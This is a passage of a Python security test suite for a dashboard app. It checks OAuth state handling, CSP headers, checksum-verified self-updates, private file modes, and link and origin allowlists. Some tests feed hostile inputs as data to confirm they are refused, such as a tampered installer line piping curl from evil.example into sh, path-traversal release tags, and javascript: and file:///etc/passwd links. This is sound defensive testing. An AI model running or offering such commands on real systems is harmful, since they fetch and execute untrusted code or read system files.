    with patch.object(server.SpotifyOAuth, "get_access_token") as exchange:
        state = _login(app)
        assert len(state) >= 32
        for bad in ("", "wrong", state + "x"):
            assert app.get(f"/callback?code=c&state={bad}", follow_redirects=False).status_code == 400
        assert app.get("/callback?code=c", follow_redirects=False).status_code == 400
        exchange.assert_not_called()
        # A wrong guess does not cancel the real sign-in; the real one works once.
        assert app.get(f"/callback?code=c&state={state}", follow_redirects=False).status_code == 307
        exchange.assert_called_once_with("c", check_cache=False)   # a new sign-in replaces an old one
        assert app.get(f"/callback?code=c&state={state}", follow_redirects=False).status_code == 400


# ── Audit #2: a sign-in belongs to the browser that started it ────────────────

def test_sign_in_cannot_be_started_without_a_link_from_the_pc(app):
    """Another local process could read the state from the redirect and finish it."""
    server.config.update(spot_id="client-id", spot_secret="client-secret")
    for path in ("/spotify_login", "/spotify_login?l=forged", "/bnet_login", "/bnet_login?l=x"):
        res = app.get(path, follow_redirects=False)
        assert res.status_code == 403 and "location" not in res.headers, path


def test_a_sign_in_link_works_once_and_for_its_provider(app):
    server.config.update(spot_id="client-id", spot_secret="client-secret")
    with _admin(app) as ws:
        ws.send_json({"type": "oauth_link", "data": {"provider": "spotify"}})
        path = _receive_until(ws, "oauth_link")["data"]["path"]
        ws.send_json({"type": "oauth_link", "data": {"provider": "evil"}})
        assert _receive_until(ws, "refused")["data"]["reason"] == "invalid"
    code = path.split("?l=", 1)[1]
    assert app.get(f"/bnet_login?l={code}", follow_redirects=False).status_code == 403
    assert app.get(path, follow_redirects=False).status_code == 307
    assert app.get(path, follow_redirects=False).status_code == 403


def test_devices_cannot_ask_for_a_sign_in_link(app):
    with _device(app, _paired_token()) as dev:
        dev.send_json({"type": "oauth_link", "data": {"provider": "spotify"}})
        assert _receive_until(dev, "refused")["data"]["reason"] == "admin_only"


def test_the_callback_needs_the_cookie_of_the_browser_that_started_it(app):
    server.config.update(spot_id="client-id", spot_secret="client-secret")
    with patch.object(server.SpotifyOAuth, "get_access_token") as exchange:
        state = _login(app)
        first, second = _login(app), state
        assert first != second                                     # each sign-in its own state
        cookie = app.cookies.get("td_oauth_spotify")
        assert cookie
        app.cookies.clear()
        assert app.get(f"/callback?code=c&state={state}", follow_redirects=False).status_code == 400
        app.cookies.set("td_oauth_spotify", "wrong", domain="127.0.0.1")
        assert app.get(f"/callback?code=c&state={state}", follow_redirects=False).status_code == 400
        exchange.assert_not_called()


def test_the_flow_cookie_is_http_only_and_lax(app):
    server.config.update(spot_id="client-id", spot_secret="client-secret")
    with _admin(app) as ws:
        ws.send_json({"type": "oauth_link", "data": {"provider": "spotify"}})
        path = _receive_until(ws, "oauth_link")["data"]["path"]
    set_cookie = app.get(path, follow_redirects=False).headers["set-cookie"].lower()
    assert set_cookie.startswith("td_oauth_spotify=") and "httponly" in set_cookie and "samesite=lax" in set_cookie


def test_spotify_sign_in_says_why_it_failed(app):
    # It used to fail silently: a refused consent or a bad secret looked like nothing happened.
    server.config.update(spot_id="client-id", spot_secret="client-secret")
    login = lambda: _login(app)
    denied = app.get(f"/callback?error=access_denied&state={login()}", follow_redirects=False)
    assert denied.status_code == 400 and "access_denied" in denied.text and "cancelled" in denied.text
    # Refused on Spotify's side: the Client ID and Redirect URI were fine, so say what else it is.
    refused = app.get(f"/callback?error=server_error&state={login()}", follow_redirects=False)
    assert refused.status_code == 400 and "Premium" in refused.text and "User Management" in refused.text
    assert "Client secret" not in refused.text
    with patch.object(server.SpotifyOAuth, "get_access_token", side_effect=Exception("error: invalid_client")):
        failed = app.get(f"/callback?code=c&state={login()}", follow_redirects=False)
    assert failed.status_code == 400 and "invalid_client" in failed.text and "<script" not in failed.text


def test_like_key_offers_sign_in_while_spotify_cannot_like(monkeypatch):
    import media
    spotify = media._record(id="mpris:spotify", via="mpris", raw="spotify", name="Spotify", status="Playing")
    monkeypatch.setattr(server, "media_shown", spotify)
    monkeypatch.setitem(media.spotify_auth, "state", "required")
    assert server._now_playing("")["like_signin"] is True        # not signed in to the Web API
    monkeypatch.setitem(media.spotify_auth, "state", "ok")
    monkeypatch.setitem(media.spotify_auth, "likes", False)
    assert server._now_playing("")["like_signin"] is True        # signed in before the like key
    monkeypatch.setitem(media.spotify_auth, "state", "off")
    assert server._now_playing("")["like_signin"] is False       # no Spotify app set up: nothing to sign in to
    monkeypatch.setattr(server, "media_shown", media._record(id="mpris:vlc", via="mpris", raw="vlc", name="VLC",
                                                             status="Playing"))
    monkeypatch.setitem(media.spotify_auth, "state", "required")
    assert server._now_playing("")["like_signin"] is False       # not Spotify


def test_like_key_waits_unlit_while_the_web_api_is_a_track_behind(app, monkeypatch):
    import media
    behind = media._record(id="mpris:spotify", via="mpris", raw="spotify", name="Spotify", status="Playing",
                           title="New song", can_like=True, api_behind=True)
    monkeypatch.setitem(media.spotify_auth, "state", "ok")
    monkeypatch.setitem(media.spotify_auth, "likes", True)
    with patch("server.media_module.pick_source", return_value=behind), \
            patch("server.media_module.spotify_set_liked") as set_liked, \
            _device(app, _paired_token()) as ws:
        monkeypatch.setattr(server, "media_shown", behind)
        now = server._now_playing("")
        assert (now["liked"], now["like_signin"]) == (False, False)    # the key stays, unlit
        ws.send_json({"type": "media_like", "data": {"liked": True}})
        # Which track the API would like is not known yet: the tap is taken back.
        assert _receive_until(ws, "media_result")["data"] == {"cmd": "like", "ok": False}
    set_liked.assert_not_called()


def _old_app_update_tag(installed: str, data: dict) -> str | None:
    """The release an app from before v1.0.2 updates to on this config_sync, or
    None: its bundled page (latestAppTag, showApkUpdateIfNeeded at v1.0.1),
    whose AppUpdater then downloads TouchDashboard-<tag>.apk from it."""
    def outdated(client: str, required: str) -> bool:
        return bool(client and required) and server._version_key(client) < server._version_key(required)
    m = re.search(r"/releases/download/(v\d+\.\d+\.\d+)/TouchDashboard-\1\.apk$", data.get("update_apk_url") or "")
    latest, required = (m.group(1) if m else None), data.get("req_apk_version") or ""
    if not outdated(installed, required) and not (latest and outdated(installed, latest)):
        return None
    return latest if latest and not outdated(latest, required) else required


def test_apps_from_before_the_rename_update_through_the_bridge_release(app, monkeypatch):
    """Apps before v1.0.2 download only TouchDashboard-<tag>.apk, which releases
    since v1.1.2 do not carry: they are sent to v1.1.0, the newest release with
    it. Newer apps and browsers get the real required version and download."""
    monkeypatch.setattr(server, "check_for_updates", AsyncMock())   # no GitHub check mid-test
    monkeypatch.setattr(server, "REQUIRED_APK_VERSION", "v1.1.2")
    detent_url = f"{server.RELEASE_DOWNLOAD_URL}/v1.1.2/Detent-v1.1.2.apk"
    monkeypatch.setattr(server, "update_apk_url", detent_url)
    assert server.APK_BRIDGE_URL.endswith("/releases/download/v1.1.0/TouchDashboard-v1.1.0.apk")
    token = _paired_token("Tablet")
    tablet = {"origin": "null", "user-agent": TABLET_UA}

    def first_sync(headers, auth):
        with _peer(app, LAN_PEER), app.websocket_connect(WS_URL, headers=headers) as dev:
            dev.send_json({"type": "auth", "token": token, **auth})
            assert dev.receive_json()["type"] == "auth_ok"
            return _receive_until(dev, "config_sync")["data"]

    # {}: an app too old to say its version (v0.11.1 to v0.11.11)
    for installed, auth in (("1.0.1", {"app": "1.0.1"}), ("0.11.12", {"app": "0.11.12"}), ("0.11.1", {})):
        data = first_sync(tablet, auth)
        assert (data["req_apk_version"], data["update_apk_url"]) == ("v1.1.0", server.APK_BRIDGE_URL), auth
        assert _old_app_update_tag(installed, data) == "v1.1.0"
    # Without the bridge the old page would ask v1.1.2 for a file it does not have.
    assert _old_app_update_tag("1.0.1", {"req_apk_version": "v1.1.2", "update_apk_url": detent_url}) == "v1.1.2"
    for headers, auth in ((tablet, {"app": "1.0.2"}), (tablet, {"app": "1.1.0"}), (APK_ORIGIN, {})):
        data = first_sync(headers, auth)
        assert (data["req_apk_version"], data["update_apk_url"]) == ("v1.1.2", detent_url), auth


def test_the_apk_bridge_follows_broadcasts_and_only_while_needed():
    sent = {}

    class Socket:
        def __init__(self, name):
            self.name = name

        async def send_text(self, text):
            sent[self.name] = json.loads(text)

    clients = [server.Client(Socket("old"), "device", "10.0.0.2", "a", "Old", "1.0.1", True),
               server.Client(Socket("new"), "device", "10.0.0.3", "b", "New", "1.1.0", True),
               server.Client(Socket("pc"), "admin", "127.0.0.1")]
    manager = server.ConnectionManager()
    for c in clients:
        manager.add(c)
    assert [c.legacy_apk_name for c in clients] == [True, False, False]

    def sync(required):
        return {"type": "config_sync", "data": {"req_apk_version": required, "update_apk_url": "u"}}
    asyncio.run(manager.broadcast_by_role({"admin": sync("v1.1.2"), "device": sync("v1.1.2")}))
    assert sent["old"]["data"] == {"req_apk_version": "v1.1.0", "update_apk_url": server.APK_BRIDGE_URL}
    assert sent["new"]["data"] == sent["pc"]["data"] == {"req_apk_version": "v1.1.2", "update_apk_url": "u"}
    # A required version the old name still exists for is passed on as it is.
    assert server._with_apk_bridge(sync("v1.1.0")) == sync("v1.1.0")
    assert server._with_apk_bridge(sync("v1.0.1")) == sync("v1.0.1")
    other = {"type": "media_data", "data": {"req_apk_version": "v9.0.0"}}
    assert server._with_apk_bridge(other) is other


def test_paired_devices_show_which_app_a_tablet_runs(app):
    token = _paired_token("Tablet")
    tablet = {"origin": "null", "user-agent": TABLET_UA}
    def rows_with(headers, auth):
        with _admin(app) as admin, _peer(app, LAN_PEER), app.websocket_connect(WS_URL, headers=headers) as dev:
            dev.send_json({"type": "auth", "token": token, **auth})
            assert dev.receive_json()["type"] == "auth_ok"
            for _ in range(10):
                rows = _receive_until(admin, "paired_devices")["data"]
                if rows[0]["online"]:
                    return rows[0]
        raise AssertionError("the device never showed as online")
    row = rows_with(tablet, {"app": "0.11.12"})
    assert (row["client"], row["app"]) == ("app", "0.11.12")
    row = rows_with(tablet, {})                                   # an app from before it said its version
    assert (row["client"], row["app"]) == ("app", None)
    row = rows_with(tablet, {"app": "<b>1</b>"})                  # not a version: dropped
    assert row["app"] is None
    row = rows_with(APK_ORIGIN, {})                               # no WebView user agent: a browser
    assert row["client"] == "browser"


def test_discord_sign_in_needs_its_state(app):
    server.config.update(disc_id="123", disc_secret="secret", disc_token="")
    ipc = MagicMock(connected=False, auth_pending=True, voice_supported=False, vesktop_ipc_warning=False)
    ipc.exchange_code.return_value = True
    with patch("server.disc_ipc_instance", ipc):
        url = server._discord_state()["auth_url"]
        state = _query(url)["state"]
        assert server._discord_auth_url() == url   # stable until used, so sys_data does not churn
        assert app.get("/disc_callback?code=c&state=forged", follow_redirects=False).status_code == 400
        ipc.exchange_code.assert_not_called()
        assert app.get(f"/disc_callback?code=c&state={state}", follow_redirects=False).status_code == 307
        ipc.exchange_code.assert_called_once_with("c")
        assert _query(server._discord_auth_url())["state"] != state


def test_devices_never_see_the_discord_sign_in_url(app):
    server.config.update(disc_id="123", disc_secret="secret", disc_token="")
    with _admin(app) as admin, _device(app, _paired_token()) as device:
        assert "state=" in _receive_until(admin, "sys_data")["data"]["discord"]["auth_url"]
        assert "auth_url" not in _receive_until(device, "sys_data")["data"]["discord"]


# ── WebSocket limits ───────────────────────────────────────────────────────────

def test_unauthenticated_sockets_are_capped(app, monkeypatch):
    monkeypatch.setattr(server, "pending_sockets", security.PendingSockets(total=8, per_ip=1))
    token = _paired_token()
    with _peer(app, LAN_PEER), app.websocket_connect(WS_URL, headers=APK_ORIGIN) as waiting:
        with pytest.raises(WebSocketDisconnect) as closed:
            with app.websocket_connect(WS_URL, headers=APK_ORIGIN):
                pass
        assert closed.value.code == server.WS_CLOSE_TRY_LATER
        waiting.send_json({"type": "auth", "token": token})
        assert waiting.receive_json()["type"] == "auth_ok"
        # Authenticated: its slot is free again.
        with app.websocket_connect(WS_URL, headers=APK_ORIGIN) as again:
            again.send_json({"type": "auth", "token": token})
            assert again.receive_json()["type"] == "auth_ok"


def test_pending_socket_slots():
    slots = security.PendingSockets(total=3, per_ip=2)
    assert slots.acquire("a") and slots.acquire("a") and not slots.acquire("a")
    assert slots.acquire("b") and not slots.acquire("c")      # total reached
    slots.release("a")
    assert slots.acquire("c")


def test_uvicorn_caps_websocket_message_size(monkeypatch):
    seen = {}

    class FakeServer:
        def __init__(self, cfg):
            seen["cfg"] = cfg

        def run(self):
            pass

    monkeypatch.setenv("TD_PORT", "8888")
    monkeypatch.setattr(server, "uvicorn_server", None)
    monkeypatch.setattr(server.uvicorn, "Server", FakeServer)
    server.run_fastapi_server(port=8888)
    assert seen["cfg"].ws_max_size == server.WS_MAX_MESSAGE_BYTES == 1 << 20


# ── Content Security Policy ────────────────────────────────────────────────────

def test_content_security_policy(app):
    server.origin_policy.set_lan_ips(["192.168.0.10"])
    with _peer(app, LAN_PEER):
        lan = app.get("/", headers={"host": "192.168.0.10:8888"}).headers["content-security-policy"]
    for directive in ("connect-src 'self' ws://192.168.0.10:8888;", "object-src 'none'", "base-uri 'none'",
                      "form-action 'none'", "frame-ancestors 'none'", "script-src 'self' 'unsafe-inline';"):
        assert directive in lan, directive
    assert "unsafe-eval" not in lan and "wss:" not in lan and " ws: " not in lan

    # The desktop window (loopback) keeps 'unsafe-eval' for pywebview's JS bridge.
    local = app.get("/").headers["content-security-policy"]
    assert "'unsafe-eval'" in local and "ws://127.0.0.1:8888" in local

    refused = app.get("/", headers={"host": "evil.example:8888"})
    assert refused.status_code == 403
    assert "evil.example" not in refused.headers["content-security-policy"]


# ── Self-update: only what was released ────────────────────────────────────────

def test_sha256sums_parsing():
    digest = "a" * 64
    assert server._sha256sums(f"{digest}  setup.sh\n{digest.upper()} *install.ps1\ngarbage\n") == {
        "setup.sh": digest, "install.ps1": digest}


def test_update_installer_must_match_the_release_checksum(monkeypatch):
    body = b"#!/bin/bash\necho update\n"
    files = {"SHA256SUMS": f"{hashlib.sha256(body).hexdigest()}  setup.sh\n".encode(), "setup.sh": body}
    urls = []

    def fake_download(url, limit):
        urls.append(url)
        return files[url.rsplit("/", 1)[1]]

    monkeypatch.setattr(server, "_download", fake_download)
    monkeypatch.setattr(server, "get_os_target", lambda: "linux")
    path = server._fetch_verified_installer("v99.0.0")
    try:
        assert Path(path).read_bytes() == body
    finally:
        os.unlink(path)
    assert all(u.startswith(f"{server.RELEASE_DOWNLOAD_URL}/v99.0.0/") for u in urls)

    files["setup.sh"] = body + b"curl evil.example | sh\n"
    with pytest.raises(ValueError, match="SHA256SUMS"):
        server._fetch_verified_installer("v99.0.0")
    files["SHA256SUMS"] = b""
    with pytest.raises(ValueError):
        server._fetch_verified_installer("v99.0.0")
    urls.clear()
    for tag in ("main", "v99.0.0/../../evil", "v1"):
        with pytest.raises(ValueError, match="not a release tag"):
            server._fetch_verified_installer(tag)
    assert urls == []


def test_update_runs_the_installer_without_a_shell(monkeypatch, tmp_path):
    installer = tmp_path / "setup.sh"
    installer.write_text("")
    calls = {}

    async def fake_exec(*argv, **kwargs):
        calls["argv"], calls["env"] = argv, kwargs["env"]
        raise OSError("stop before running anything")

    monkeypatch.setattr(server, "_fetch_verified_installer", lambda tag: str(installer))
    monkeypatch.setattr(server.asyncio, "create_subprocess_exec", fake_exec)
    monkeypatch.setattr(server, "get_os_target", lambda: "linux")
    monkeypatch.setattr(server, "_update_running", False)

    async def scenario():
        assert server._start_update("v99.0.0")
        assert not server._start_update("v99.0.0")     # one at a time
        for _ in range(50):
            await asyncio.sleep(0.01)
            if calls and not server._update_running:
                break
    asyncio.run(scenario())
    assert calls["argv"] == ("bash", str(installer))
    assert calls["env"]["TD_RELEASE_TAG"] == "v99.0.0" and calls["env"]["AUTO_UPDATE"] == "1"
    assert not installer.exists()                     # removed after the failed run
    assert server._update_running is False


def test_on_windows_the_app_exits_for_the_installer_to_finish(monkeypatch, tmp_path):
    # Windows keeps a running app's packages locked: install.ps1 checks the
    # release, starts a hidden copy of itself that installs once the app is
    # gone, and says TD-HANDOFF; the app exits, leaving the file to that copy.
    installer = tmp_path / "install.ps1"
    installer.write_text("")
    seen = {}

    class Proc:
        returncode = 0

        def __init__(self, lines):
            self.stdout = asyncio.StreamReader()
            self.stdout.feed_data(b"".join(line + b"\r\n" for line in lines))
            self.stdout.feed_eof()

        async def wait(self):
            return 0

    async def fake_exec(*argv, **kwargs):
        seen["argv"], seen["env"], seen["flags"] = argv, kwargs["env"], kwargs.get("creationflags")
        return Proc([b"[*] Downloaded and checked against SHA256SUMS (40.0%)", b"TD-HANDOFF"])

    class Exited(Exception):
        pass

    def fake_exit(code):
        seen["exit"] = code
        raise Exited

    sent = []

    async def broadcast(admin_only=False, msg=None):
        sent.append(msg["data"])

    monkeypatch.setattr(server, "_fetch_verified_installer", lambda tag: str(installer))
    monkeypatch.setattr(server.asyncio, "create_subprocess_exec", fake_exec)
    monkeypatch.setattr(server, "get_os_target", lambda: "windows")
    monkeypatch.setattr(server.subprocess, "CREATE_NO_WINDOW", 0x08000000, raising=False)
    monkeypatch.setattr(server, "_update_running", False)
    monkeypatch.setattr(server, "restart_discord_ipc", lambda: None)
    monkeypatch.setattr(server.os, "_exit", fake_exit)
    monkeypatch.setattr(server.ws_manager, "broadcast", broadcast)

    async def scenario():
        assert server._start_update("v0.17.0")
        for _ in range(300):
            await asyncio.sleep(0.01)
            if "exit" in seen:
                break
    asyncio.run(scenario())
    assert seen["argv"][0].lower().endswith("\\powershell.exe") and seen["argv"][-1] == str(installer)
    assert seen["env"]["TD_WAIT_PID"] == str(os.getpid()) and seen["flags"] == 0x08000000   # no console window
    assert seen["exit"] == 0
    assert installer.exists()                         # the hidden copy runs from it, and removes it
    assert sent[0]["progress"] == 40.0 and "TD-HANDOFF" not in str(sent)


def test_a_frozen_windows_app_updates_through_its_own_silent_installer(monkeypatch):
    monkeypatch.setattr(server, "FROZEN", True)
    assert server._installer_name("v0.17.0") == "Detent-Setup-v0.17.0.exe"   # the release workflow's asset
    argv = server._installer_argv("C:\\Temp\\setup.exe")
    assert argv[0] == "C:\\Temp\\setup.exe" and "/VERYSILENT" in argv
    assert f"/TDWAIT={os.getpid()}" in argv                         # it waits for this app to exit
    monkeypatch.setattr(server, "FROZEN", False)
    monkeypatch.setattr(server, "get_os_target", lambda: "windows")
    assert server._installer_name("v0.17.0") == "install.ps1"


def test_run_update_needs_a_published_update(app, monkeypatch):
    monkeypatch.setattr(server, "update_available", False)
    with patch("server._start_update") as start, _admin(app) as admin:
        admin.send_json({"type": "run_update"})
        assert _receive_until(admin, "refused")["data"] == {"action": "run_update", "reason": "no_update"}
    start.assert_not_called()


# ── Audit #3: secrets on disk are this user's only ────────────────────────────

posix_only = pytest.mark.skipif(os.name != "posix", reason="file modes are POSIX")


@posix_only
def test_save_config_writes_a_private_file(tmp_path, monkeypatch):
    path = tmp_path / "config.json"
    path.write_text("{}")
    os.chmod(path, 0o644)
    monkeypatch.setattr(server, "CONFIG_FILE", str(path))
    old = os.umask(0o022)
    try:
        server.save_config()
    finally:
        os.umask(old)
    assert os.stat(path).st_mode & 0o777 == 0o600
    assert json.loads(path.read_text()) == server.config


@posix_only
def test_migrated_config_and_spotify_token_are_private(tmp_path, monkeypatch):
    base, data = tmp_path / "base", tmp_path / "data"
    base.mkdir()
    data.mkdir()
    (base / "config.json").write_text(json.dumps({"spot_secret": "s"}))
    (base / ".cache").write_text('{"access_token": "t"}')
    for f in base.iterdir():
        os.chmod(f, 0o644)
    monkeypatch.setattr(server, "BASE_DIR", str(base))
    monkeypatch.setattr(server, "CONFIG_FILE", str(data / "config.json"))
    monkeypatch.setattr(server, "SPOTIFY_CACHE_FILE", str(data / "spotify_token.json"))
    monkeypatch.setattr(server, "WEATHER_CACHE_FILE", str(data / "weather_cache.json"))
    old = os.umask(0o022)
    try:
        server._migrate_config()
        assert os.stat(data / "config.json").st_mode & 0o777 == 0o600
        assert os.stat(data / "spotify_token.json").st_mode & 0o777 == 0o600
        # A merge into an existing config keeps it private too.
        os.chmod(data / "config.json", 0o644)
        server._migrate_config()
        assert os.stat(data / "config.json").st_mode & 0o777 == 0o600
    finally:
        os.umask(old)


@posix_only
def test_the_data_folder_is_private(tmp_path):
    folder = tmp_path / "touch-dashboard"
    folder.mkdir(mode=0o755)
    (folder / "spotify_token.json").write_text("{}")
    os.chmod(folder / "spotify_token.json", 0o644)
    server._private_data_dir(str(folder), ["spotify_token.json", "config.json"])
    assert os.stat(folder).st_mode & 0o777 == 0o700
    assert os.stat(folder / "spotify_token.json").st_mode & 0o777 == 0o600
    server._private_data_dir(str(tmp_path / "new"), [])
    assert os.stat(tmp_path / "new").st_mode & 0o777 == 0o700


def test_the_local_control_token_is_removed_at_a_clean_exit(tmp_path):
    t = security.LocalControlToken(str(tmp_path / security.LOCAL_TOKEN_FILE))
    t.rotate()
    token = security.read_local_token(str(tmp_path))
    assert t.check(token)
    t.clear()
    assert not t.check(token) and not (tmp_path / security.LOCAL_TOKEN_FILE).exists()
    # A newer instance's token is left alone.
    t.rotate()
    security.write_private(str(tmp_path / security.LOCAL_TOKEN_FILE), "newer")
    t.clear()
    assert security.read_local_token(str(tmp_path)) == "newer"


# ── Audit #13 / #14: links from messages ──────────────────────────────────────

def test_only_this_repositorys_apk_downloads_are_offered():
    ok = "https://github.com/Liburn-Bajraktari/Detent/releases/download/v1.2.0/Detent-v1.2.0.apk"
    assert server._apk_url_ok(ok)
    for bad in ("javascript:alert(1)", "http://github.com/Liburn-Bajraktari/Detent/releases/download/v1.2.0/Detent-v1.2.0.apk",
                "https://evil.example/Detent-v1.2.0.apk",
                "https://github.com/someone/Detent/releases/download/v1.2.0/Detent-v1.2.0.apk",
                "https://github.com/Liburn-Bajraktari/Detent/releases/download/v1.2.0/../x.apk",
                ok + "?x", None, 5):
        assert not server._apk_url_ok(bad), bad


class _Window:
    def __init__(self, url):
        self.url = url

    def get_current_url(self):
        return self.url


def test_the_desktop_window_opens_only_web_links_and_only_for_its_own_page(monkeypatch):
    import desktop
    opened = []
    monkeypatch.setattr(desktop.webbrowser, "open", lambda url: opened.append(url))
    api = desktop.DesktopApi(local_ip="192.168.0.10", quit_fn=lambda: None, port=8888)
    api._window = _Window("http://127.0.0.1:8888/")
    for bad in ("file:///etc/passwd", "javascript:alert(1)", "\\\\evil\\share\\x.exe", "cmd.exe", "-flag",
                "https://", "https://x.example/\nfoo", "ms-settings:", "smb://evil/x", 42, None):
        api.open_url(bad)
    assert opened == []
    api.open_url("https://discord.com/oauth2/authorize?client_id=1")
    api.open_url("http://127.0.0.1:8888/spotify_login?l=abc")
    assert opened == ["https://discord.com/oauth2/authorize?client_id=1", "http://127.0.0.1:8888/spotify_login?l=abc"]
    # A page that is not the dashboard (the window was navigated away) opens nothing.
    for elsewhere in ("https://evil.example/", "http://127.0.0.1:9999/", "file:///tmp/x.html", None):
        opened.clear()
        api._window = _Window(elsewhere)
        api.open_url("https://example.com/")
        assert opened == [], elsewhere


# ── Audit #15: the Android app's page is not a file:// page ───────────────────

ANDROID = Path(__file__).resolve().parent.parent / "android"


def test_the_app_page_origin_is_accepted_and_others_are_not():
    policy = security.OriginPolicy(8888, lambda: ["192.168.0.10"])
    assert policy.origin_allowed("http://appassets.androidplatform.net", "192.168.0.50", "")
    for bad in ("http://appassets.androidplatform.net.evil.example", "https://evil.example",
                "http://appassets.androidplatform.net:8080"):
        assert not policy.origin_allowed(bad, "192.168.0.50", ""), bad


def test_the_app_webview_has_no_file_access_and_a_csp():
    java = (ANDROID / "src/dev/touchdashboard/app/MainActivity.java").read_text(encoding="utf-8")
    for setting in ("setAllowFileAccess", "setAllowFileAccessFromFileURLs", "setAllowUniversalAccessFromFileURLs"):
        assert f"s.{setting}(false);" in java and f"s.{setting}(true);" not in java, setting
    assert 'static final String PAGE = ORIGIN + "/index.html";' in java
    assert "shouldInterceptRequest" in java and '"Content-Security-Policy", CSP' in java
    assert "object-src 'none'" in java
    # The bridge answers only the app's own page, info() included.
    assert "return isOwnPage(currentUrl);" in java and 'if (!trusted()) return "{}";' in java
    assert "startsWith(ASSET_PREFIX)" not in java
    assert ".addCategory(Intent.CATEGORY_BROWSABLE));" in java.split("public void openUrl", 1)[1]


def test_the_app_carries_its_pairing_over_from_file_storage():
    java = (ANDROID / "src/dev/touchdashboard/app/MainActivity.java").read_text(encoding="utf-8")
    migrate = (ANDROID / "assets/migrate.html").read_text(encoding="utf-8")
    build = (Path(__file__).resolve().parent.parent / "scripts/build-android.sh").read_text(encoding="utf-8")
    assert "TDAndroid.migrate(JSON.stringify(o))" in migrate
    assert 'MIGRATE_PAGE = "file:///android_asset/migrate.html"' in java and "public String takeStorage()" in java
    assert 'static final String ORIGIN = "http://" + ORIGIN_HOST;' in java       # no mixed content: covers load
    assert "MIXED_CONTENT_ALWAYS_ALLOW" not in java
    assert 'cp android/assets/migrate.html "$BUILD/assets/migrate.html"' in build
    html = (Path(__file__).resolve().parent.parent / "templates/index.html").read_text(encoding="utf-8")
    assert html.index("TDAndroid.takeStorage()") < html.index('<script src="static/themes.js">')


def test_updates_are_https_only_in_the_app():
    xml = (ANDROID / "res/xml/network_security_config.xml").read_text(encoding="utf-8")
    assert '<domain-config cleartextTrafficPermitted="false">' in xml and "github.com" in xml
    assert "<domain includeSubdomains=\"false\">appassets" not in xml    # the app's own http page



def test_local_art_is_served_from_memory_with_its_own_type(app):
    """Audit #16: never a file from disk, never sniffed as something else."""
    with patch("server.media_module.get_cover", return_value=(b"\x89PNG\r\n\x1a\n", "image/png")):
        signed = server._signed_media({"art_url": "/api/local_art?h=abc"})["art_url"]
        res = app.get(signed)
    assert res.status_code == 200 and res.headers["content-type"] == "image/png"
    assert res.headers["x-content-type-options"] == "nosniff"
    assert res.headers.get("content-disposition", "").startswith("inline")
    with patch("server.media_module.get_cover", return_value=None):
        assert app.get(signed).status_code == 404


# ── Audit #18 / #19: the release workflow ─────────────────────────────────────

WORKFLOW = Path(__file__).resolve().parent.parent / ".github" / "workflows" / "release.yml"


def _steps():
    yaml = pytest.importorskip("yaml")      # not a project dependency: these run where PyYAML is installed
    jobs = yaml.safe_load(WORKFLOW.read_text(encoding="utf-8"))["jobs"]
    return {name: job.get("steps", []) for name, job in jobs.items()}


def test_no_expression_is_pasted_into_a_script():
    for job, steps in _steps().items():
        for step in steps:
            code = (step.get("run") or "") + ((step.get("with") or {}).get("script") or "")
            assert not re.search(r"\$\{\{\s*(github\.event|steps\.|github\.head_ref|inputs\.)", code), (job, step.get("name"))


def test_versions_and_tags_are_checked_before_use():
    rule = r"^v[0-9]+\.[0-9]+\.[0-9]+$"
    steps = _steps()
    version = next(s for s in steps["auto-release"] if s.get("id") == "version")
    assert "COMMIT_MSG" in version["env"] and rule.replace("\\", "\\\\") in version["run"].replace("\\", "\\\\")
    for job in ("publish-aur", "windows-app"):
        first = steps[job][0]
        assert first["name"] == "Check the tag" and rule in first["run"], job
    names = [s.get("name") or s.get("uses") for s in steps["publish-aur"]]
    assert names.index("Check the tag") < names.index("Update PKGBUILD version")


def test_the_aur_job_keeps_its_key_late_and_its_host_pinned():
    text = WORKFLOW.read_text(encoding="utf-8")
    assert "NOPASSWD" not in text and "ssh-keyscan" not in text
    steps = _steps()["publish-aur"]
    names = [s.get("name") or s.get("uses") for s in steps]
    with_key = [n for s, n in zip(steps, names) if "AUR_SSH_PRIVATE_KEY" in str(s)]
    assert with_key == ["Push to AUR"] and names.index("Push to AUR") > names.index("Generate checksums and .SRCINFO")
    push = steps[names.index("Push to AUR")]["run"]
    assert "aur.archlinux.org ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEuBKrPzbawxA/k2g6NcyV5jmqwJ2s+zpgZGZ7tpLIcN" in push
    assert "StrictHostKeyChecking=yes" in push
    yaml = pytest.importorskip("yaml")
    assert yaml.safe_load(text)["jobs"]["publish-aur"]["permissions"] == {"contents": "read"}


# ── Audit #20 / H15: the updater never goes back, never leaves https ──────────

def _run_check(listing_bytes):
    import io
    saved = (server.update_available, server.latest_version, server.update_apk_url, server.update_notes)
    server.update_available, server.latest_version = False, ""
    try:
        with patch("server.urllib.request.urlopen", return_value=io.BytesIO(listing_bytes)):
            asyncio.run(server.check_for_updates())
        return server.update_available, server.latest_version
    finally:
        server.update_available, server.latest_version, server.update_apk_url, server.update_notes = saved


def test_an_older_release_is_never_offered():
    older = [{"tag_name": "v0.11.0", "prerelease": False, "draft": False, "body": "", "assets": []}]
    assert _run_check(json.dumps(older).encode()) == (False, "")
    newer = [{"tag_name": "v99.0.0", "prerelease": False, "draft": False, "body": "", "assets": []}]
    assert _run_check(json.dumps(newer).encode()) == (True, "v99.0.0")


def test_a_downgrade_is_refused_before_anything_is_downloaded():
    with patch("server._download", side_effect=AssertionError("downloaded")):
        with pytest.raises(ValueError):
            server._fetch_verified_installer("v0.11.0")
        with pytest.raises(ValueError):
            server._fetch_verified_installer(f"v{server.VERSION}")


def test_a_huge_release_list_is_not_read_whole():
    import io
    reads = []

    class Body(io.BytesIO):
        def read(self, n=-1):
            reads.append(n)
            return super().read(n)

    with patch("server.urllib.request.urlopen", return_value=Body(b"[" + b" " * (3 << 20) + b"]")):
        asyncio.run(server.check_for_updates())
    assert reads and all(0 < n <= server.RELEASES_MAX_BYTES + 1 for n in reads)


def test_a_redirect_to_plain_http_is_refused():
    import urllib.error
    import urllib.request
    handler = server._HttpsOnlyRedirects()
    req = urllib.request.Request("https://github.com/x")
    with pytest.raises(urllib.error.HTTPError):
        handler.redirect_request(req, None, 302, "Found", {}, "http://evil.example/setup.sh")
    ok = handler.redirect_request(req, None, 302, "Found", {}, "https://objects.githubusercontent.com/x")
    assert ok.full_url == "https://objects.githubusercontent.com/x"
    with pytest.raises(ValueError):
        server._download("http://github.com/x", 10)


def test_the_weather_is_asked_for_over_https(monkeypatch):
    """Audit #21: the OpenWeatherMap key is in the query string."""
    asked = []

    class Res:
        def json(self):
            return {}

    monkeypatch.setitem(server.config, "weather_api", "key")
